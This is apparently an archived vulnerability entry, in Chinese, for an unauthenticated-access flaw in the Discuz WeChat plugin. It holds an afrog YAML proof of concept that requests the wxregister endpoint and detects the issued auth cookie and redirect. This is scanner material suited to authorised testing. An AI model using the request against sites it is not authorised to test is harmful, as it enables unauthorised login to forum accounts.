---
title: 'discuz-wechat-plugins-unauth: Discuz Wechat Plugins Unauth'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Discuz Wechat Plugins Unauth
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/discuz-wechat-plugins-unauth.yaml
biupoc_url: https://poc.biu.life/ti/DpV700sqMKeJB6kbNIvhxRY1S68KjRW-iV-up_TeHPDnn00L-ZDhZoC7FqCANKsevKm1krFVkQKv8I64p8Zs4ms-rVI
references:
- https://github.com/emadshanab/goby_poc5/blob/main/Discuz_Wechat_Plugins_Unauth.json
- https://s4e.io/tools/discuz-wechat-plugins-privilege-escalation
- https://github.com/advisories/GHSA-53cv-6j2x-jm64
- https://nvd.nist.gov/vuln/detail/CVE-2018-20423
- https://cve.imfht.com/poc_detail/90a37e4b783dd1fa4703414da5164e325bd3e72a
- https://www.ddosi.org/afrog/
- https://github.com/HimmelAward/Goby_POC/blob/main/README.md
- https://nvd.nist.gov/vuln/detail/CVE-2018-20424
---

# discuz-wechat-plugins-unauth: Discuz Wechat Plugins Unauth

> 数据来源：[BiuPoC](https://poc.biu.life/ti/DpV700sqMKeJB6kbNIvhxRY1S68KjRW-iV-up_TeHPDnn00L-ZDhZoC7FqCANKsevKm1krFVkQKv8I64p8Zs4ms-rVI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Discuz Wechat Plugins Unauth
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Discuz Wechat Plugins Unauth

## PoC

```yaml
id: discuz-wechat-plugins-unauth

info:
  name: Discuz Wechat Plugins Unauth
  author: JrD
  severity: high
  description: |-
    Discuz Wechat Plugins Unauth
  tags: discuz,wechat,unauth
  created: 2023/08/13

rules:
  r0:
    request:
      method: GET
      path: /plugin.php?id=wechat:wechat&ac=wxregister
    expression: response.status == 302 && "set-cookie" in response.headers && response.headers["set-cookie"].contains("auth") && "location" in response.headers && response.headers["location"].contains("wsq.discuz.com")
expression: r0()
```

独立文件：[`pocs/2025/2025_discuz-wechat-plugins-unauth-discuz-wechat-plugins-unauth.yaml`](../../pocs/2025/2025_discuz-wechat-plugins-unauth-discuz-wechat-plugins-unauth.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/discuz-wechat-plugins-unauth.yaml
- https://github.com/emadshanab/goby_poc5/blob/main/Discuz_Wechat_Plugins_Unauth.json
- https://s4e.io/tools/discuz-wechat-plugins-privilege-escalation
- https://github.com/advisories/GHSA-53cv-6j2x-jm64
- https://nvd.nist.gov/vuln/detail/CVE-2018-20423
- https://cve.imfht.com/poc_detail/90a37e4b783dd1fa4703414da5164e325bd3e72a
- https://www.ddosi.org/afrog/
- https://github.com/HimmelAward/Goby_POC/blob/main/README.md
- https://nvd.nist.gov/vuln/detail/CVE-2018-20424
